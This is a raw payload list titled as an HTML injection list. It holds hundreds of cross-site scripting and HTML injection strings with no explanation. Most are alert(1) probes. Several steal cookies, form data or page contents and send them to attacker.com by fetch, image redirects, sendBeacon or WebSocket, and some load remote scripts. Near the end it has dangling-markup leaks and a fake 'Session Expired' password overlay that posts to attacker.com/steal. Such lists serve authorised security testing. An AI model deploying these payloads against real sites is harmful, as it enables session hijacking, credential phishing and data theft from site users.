# -HTML-Injection-Payload-List
<script>alert(1)</script>
<script>alert('Stored HTML Injection')</script>
<script>alert('Reflected HTML Injection')</script>
<script>alert(document.domain)</script>
<script>alert(document.cookie)</script>
<script>fetch('//attacker.com/steal?c='+document.cookie)</script>
<script>new Function('alert(1)')()</script>
<script>setTimeout('alert(1)',0)</script>
<script>setInterval('alert(1)',100)</script>
<script>eval(atob('YWxlcnQoMSk='))</script>
<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>
<script>eval(\x61\x6c\x65\x72\x74\x28\x31\x29)</script>
<script>location='data:text/html,<script>alert(1)<\/script>'</script>
<script src=//attacker.com/xss.js></script>
<script src="data:;,alert(1)"></script>
<script href="data:;,alert(1)"></script>
<script><script\x3Ealert(1)</script>
<script%20%0a>alert(1)</script>
<<script>script>alert(1)</script>
%3Csvg%20onload=alert(1)%3E
<!--><script>alert(1)</script>
--!><script>alert(1)</script>
<![CDATA[<script>alert(1)</script>]]>
<?xml version="1.0"?><script>alert(1)</script>
%00<script>alert(1)</script>
<svg><script>alert(1)</script></svg>
<svg/onload=alert(1)>
<svg/onload=alert('Stored HTML Injection')>
<svg/onload=alert('Reflected HTML Injection')>
<svg/onload=Function\fetch`//xss.evil`()>
<svg/onload=Function\console.log\1337`()>
<svg/onload=setTimeout\prompt\1337`>
<svg/onload=import(/\\attacker.com/)>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><set onbegin=alert(1) attributeName=x to=1>
<svg><script xlink:href="data:text/javascript,alert(1)"></script></svg>
<svg><svg/onload=eval(name)>
<svg/onload=eval(`'`+URL)>
<svg/onload=location=name>
<math><mi xlink:href="javascript:alert(1)">x</math>
<math><maction xlink:href="data:text/html,<svg onload=alert(1)>"></maction>
<img src=x onerror=alert(1)>
<img src=x onerror=alert('Stored HTML Injection')>
<img src=x onerror=alert('Reflected HTML Injection')>
<img src=x onerror=confirm(1)>
<img src=x onerror=prompt(1)>
<img src=x onerror=eval(name)>
<img src=x onerror=eval(`'`+URL)>
<img src=x onerror=Function\location.href=`//attacker.com`()>
<img src=x onerror=setTimeout('alert(1)',0)>
<img src=x onerror=location='//attacker.com?'+document.cookie>
<img src="javascript:alert(1)">
<img src="javascript:alert('Stored HTML Injection')">
<img src="javascript:alert('Reflected HTML Injection')">
<img src="javascript:alert(String.fromCharCode(88,83,83))">
<img src=1 onerror=eval("window['al'%2B'ert'](1)")>
<img/src/onerror=eval(name)>
<img/src/onerror=eval(`'`+URL)>
<img src="x" onmouseover="alert(1)">
<img src="x" onmouseover="alert('Stored HTML Injection')">
<img src=1 href=1 onerror=alert(1)>
<img src=1 href=1 onerror=alert('Stored HTML Injection')>
<input type="image" src="javascript:alert(1)">
<input type="image" src="javascript:alert('Stored HTML Injection')">
<input type="image" src="javascript:alert('Reflected HTML Injection')">
<input type="hidden" onkeypress="alert(1)">
<input type="hidden" onkeypress="alert('Stored HTML Injection')">
<input type="text" value="><img src=x onerror=alert(1)">
<input type="text" value="><img src=x onerror=alert('XSS')">
<input onfocus=alert(1) autofocus>
<input onfocus="alert(1)" autofocus>
<input oninput=alert(1) autofocus>
<select onfocus=alert(1) autofocus>
<textarea onfocus=alert(1) autofocus>
<textarea onchange="alert(1)">
<textarea onchange="alert('Stored HTML Injection')">
<keygen onfocus=alert(1) autofocus>
<body onload=alert(1)>
<body onload=alert('Stored HTML Injection')>
<body onload=alert('Reflected HTML Injection')>
<body onpageshow=alert(1)>
<body onbeforeprint=console.log(1)>
<body onbeforeunload=navigator.sendBeacon('//attacker.com/',document.body.innerHTML)>
<body onhashchange=alert(1)>
<body onpopstate=alert(1)>
<body background="javascript:alert(1)">
<body background="javascript:alert('Stored HTML Injection')">
<body background="javascript:alert('Reflected HTML Injection')">
<details open ontoggle=alert(1)>
<details open ontoggle="alert(1)"></details>
<dialog open onclose=alert(1)>
<marquee onstart=alert(1)>
<marquee onstart=alert('Stored HTML Injection')>
<marquee onstart=alert('Reflected HTML Injection')>
<marquee onfinish=Function\prompt\1`()>
<iframe src="javascript:alert(1)">
<iframe src="javascript:alert('Stored HTML Injection')">
<iframe src="javascript:alert('Reflected HTML Injection')">
<iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
<iframe srcdoc="<svg onload=alert(1)>">
<iframe/onload=src=top.name>
<iframe/onload=eval(`'`+URL)>
<iframe/onload=src=top[0].name+/\attacker.com?/>
<iframe/srcdoc="<svg><script/href=//attacker.com />">
<iframe/srcdoc="<script/src=//attacker.com></script>">
<iframe src="data:text/html;charset=utf-16,%00%3C%00s%00c%00r%00i%00p%00t%00%3E%00a%00l%00e%00r%00t%00%281%29%00%3C%00/%00s%00c%00r%00i%00p%00t%00%3E">
<object data="javascript:alert(1)">
<object data="javascript:alert('Stored HTML Injection')">
<object data="javascript:alert('Reflected HTML Injection')">
<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
<embed src="javascript:alert(1)">
<embed src="javascript:alert('Stored HTML Injection')">
<embed src="javascript:alert('Reflected HTML Injection')">
<embed src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
<a href="javascript:alert(1)">Click me</a>
<a href="javascript:alert('Stored HTML Injection')">Click me</a>
<a href="javascript:alert('Reflected HTML Injection')">Click me</a>
<a href="data:text/html,<script>alert(1)</script>">Click me</a>
<a href="javascript:alert(String.fromCharCode(88,83,83))">Click me</a>
<a href="javascript:void(0)" onmouseover="alert(1)">Click me</a>
<a href="javascript:void(0)" onmouseover="alert(String.fromCharCode(88,83,83))">Click me</a>
<a href="javascript:window.onerror=alert;throw%201">Click me</a>
<base href="//attacker.com/">
<base href="javascript:alert(1)">
<base href="javascript:alert('Stored HTML Injection')">
<base href="javascript:alert('Reflected HTML Injection')">
<audio src=x onerror=alert(1)>
<audio onloadstart="alert(1)">
<audio onloadstart="alert('Stored HTML Injection')">
<audio onloadstart="alert('Reflected HTML Injection')">
<audio oncanplay=alert(1)><source src="valid.wav"></audio>
<audio/src/onerror=eval(name)>
<video src=x onerror=alert(1)>
<video><source onerror="javascript:alert(1)">
<video><source onerror="javascript:alert(String.fromCharCode(88,83,83))">
<video oncanplaythrough=alert(1)><source src="valid.mp4"></video>
<form onsubmit="alert(1)">
<form onsubmit="alert('Stored HTML Injection')">
<form onsubmit="alert('Reflected HTML Injection')">
<form action="javascript:alert(1)"><input type=submit>
<isindex type=image src=1 onerror=alert(1)>
<isindex action=javascript:alert(1) type=image>
<list onmouseover=alert(1)>
<menu onmouseover=alert(1)>
<menuitem onmouseover=alert(1)>
<option onmouseover=alert(1)>
<select onmouseover=alert(1)>
<textarea onmouseover=alert(1)>
<keygen onmouseover=alert(1)>
<output onmouseover=alert(1)>
<progress onmouseover=alert(1)>
<meter onmouseover=alert(1)>
<time onmouseover=alert(1)>
<wbr onmouseover=alert(1)>
<track onmouseover=alert(1)>
<source onmouseover=alert(1)>
<param onmouseover=alert(1)>
<map onmouseover=alert(1)>
<area onmouseover=alert(1)>
<datalist onmouseover=alert(1)>
<fieldset onmouseover=alert(1)>
<legend onmouseover=alert(1)>
<label onmouseover=alert(1)>
<button onmouseover=alert(1)>
<button onclick="alert(1)">Click</button>
<command onmouseover=alert(1)>
<summary onmouseover=alert(1)>
<article onmouseover=alert(1)>
<section onmouseover=alert(1)>
<nav onmouseover=alert(1)>
<aside onmouseover=alert(1)>
<h1 onmouseover=alert(1)>
<h2 onmouseover=alert(1)>
<h3 onmouseover=alert(1)>
<h4 onmouseover=alert(1)>
<h5 onmouseover=alert(1)>
<h6 onmouseover=alert(1)>
<header onmouseover=alert(1)>
<footer onmouseover=alert(1)>
<address onmouseover=alert(1)>
<main onmouseover=alert(1)>
<p onmouseover=alert(1)>
<p onclick="alert(1)">Click</p>
<hr onmouseover=alert(1)>
<pre onmouseover=alert(1)>
<blockquote onmouseover=alert(1)>
<ol onmouseover=alert(1)>
<ul onmouseover=alert(1)>
<li onmouseover=alert(1)>
<dl onmouseover=alert(1)>
<dt onmouseover=alert(1)>
<dd onmouseover=alert(1)>
<table onmouseover=alert(1)>
<caption onmouseover=alert(1)>
<th onmouseover=alert(1)>
<tr onmouseover=alert(1)>
<td onmouseover=alert(1)>
<thead onmouseover=alert(1)>
<tbody onmouseover=alert(1)>
<tfoot onmouseover=alert(1)>
<col onmouseover=alert(1)>
<colgroup onmouseover=alert(1)>
<font onmouseover=alert(1)>
<center onmouseover=alert(1)>
<u onmouseover=alert(1)>
<b onmouseover=alert(1)>
<i onmouseover=alert(1)>
<s onmouseover=alert(1)>
<strike onmouseover=alert(1)>
<tt onmouseover=alert(1)>
<big onmouseover=alert(1)>
<small onmouseover=alert(1)>
<sub onmouseover=alert(1)>
<sup onmouseover=alert(1)>
<q onmouseover=alert(1)>
<cite onmouseover=alert(1)>
<code onmouseover=alert(1)>
<em onmouseover=alert(1)>
<strong onmouseover=alert(1)>
<dfn onmouseover=alert(1)>
<kbd onmouseover=alert(1)>
<samp onmouseover=alert(1)>
<var onmouseover=alert(1)>
<abbr onmouseover=alert(1)>
<acronym onmouseover=alert(1)>
<applet onmouseover=alert(1)>
<object onmouseover=alert(1)>
<param onmouseover=alert(1)>
<embed onmouseover=alert(1)>
<iframe onmouseover=alert(1)>
<div onmouseenter="alert(1)">hover</div>
<div onpointerenter="alert(1)">hover</div>
<div onauxclick="alert(1)">right click</div>
<div onpointerover="alert(1)">Hover me</div>
<div style="width:expression(alert(1))"></div>
<div style="background:url('javascript:alert(1)')"></div>
<link rel="stylesheet" href="data:text/css;base64,body%7Bbackground:url(javascript:alert(1))%7D">
<style>@import 'data:text/css,body{background:url(javascript:alert(1))}';</style>
<style>@keyframes x{from {left:0;}to {left: 1000px;}};target {animation:10s x;}</style><xss id=x style="position:absolute;" onanimationcancel="alert(1)"></xss>
<xss style="animation-name:x" onanimationend="alert(1)"></xss>
<xss style="animation-duration:1s;animation-name:x;animation-iteration-count:2" onanimationiteration="alert(1)"></xss>
<xss style="animation-name:x" onanimationstart="alert(1)"></xss>
<xss oncontentvisibilityautostatechange="alert(1)" style="display:block;content-visibility:auto"></xss>
<ScRiPt>alert(1)</ScRiPt>
<SCRIPT>alert(1)</SCRIPT>
javascript:alert(1)
JaVaScRiPt:alert(1)
" onfocus=alert(1) autofocus='
' onfocus=alert(1) autofocus='
;alert(1);
*/alert(1)/*
-alert(1)-
//alert(1)
${alert(1)}
{{constructor.constructor('alert(1)')()}}
{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//')}}
{`${alert(1)}`}
{{{alert(1)}}}
<% if(1==1) { alert(1) } %>
<%= alert(1) %>
${{alert(1)}}
JSON.parse('{"user":"<img src=x onerror=alert(1)>"}')
<!-- Dangling Markup / Data Leak -->
<img src='//attacker.com? 
<img src=https://attacker.com?SECRET_DATA 
<form action="https://attacker.com"><button type="submit" style="position:fixed;top:0;left:0;width:100vw;height:100vh;opacity:0"></button><textarea name="leak">
<style><img src='https://attacker.com?
<!-- Meta refresh / redirect -->
<meta http-equiv="refresh" content="0; url=https://attacker.com">
<!-- Phishing overlay -->
<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:white;z-index:9999;text-align:center;padding-top:20%"><h1>Session Expired</h1><form action="https://attacker.com/steal" method="POST"><input type="password" name="password" placeholder="Enter your password"><input type="submit" value="Submit"></form></div>
<!-- Steal form data via onsubmit -->
<form onsubmit="fetch('//attacker.com/steal?'+new FormData(this))">
<!-- DOM Clobbering -->
<a id="x"></a><a id="x" name="y" href="//attacker.com/steal?"></a>
<form id="x"><input name="y" value="clobbered"></form>
<img name="x" id="y">
<!-- WebSocket exfiltration -->
<script>new WebSocket('ws://attacker.com:8080').onopen=function(){this.send(document.cookie)}</script>
<!-- postMessage XSS -->
<iframe src="https://attacker.com/postmessage.html" onload="this.contentWindow.postMessage('xss','*')"></iframe>
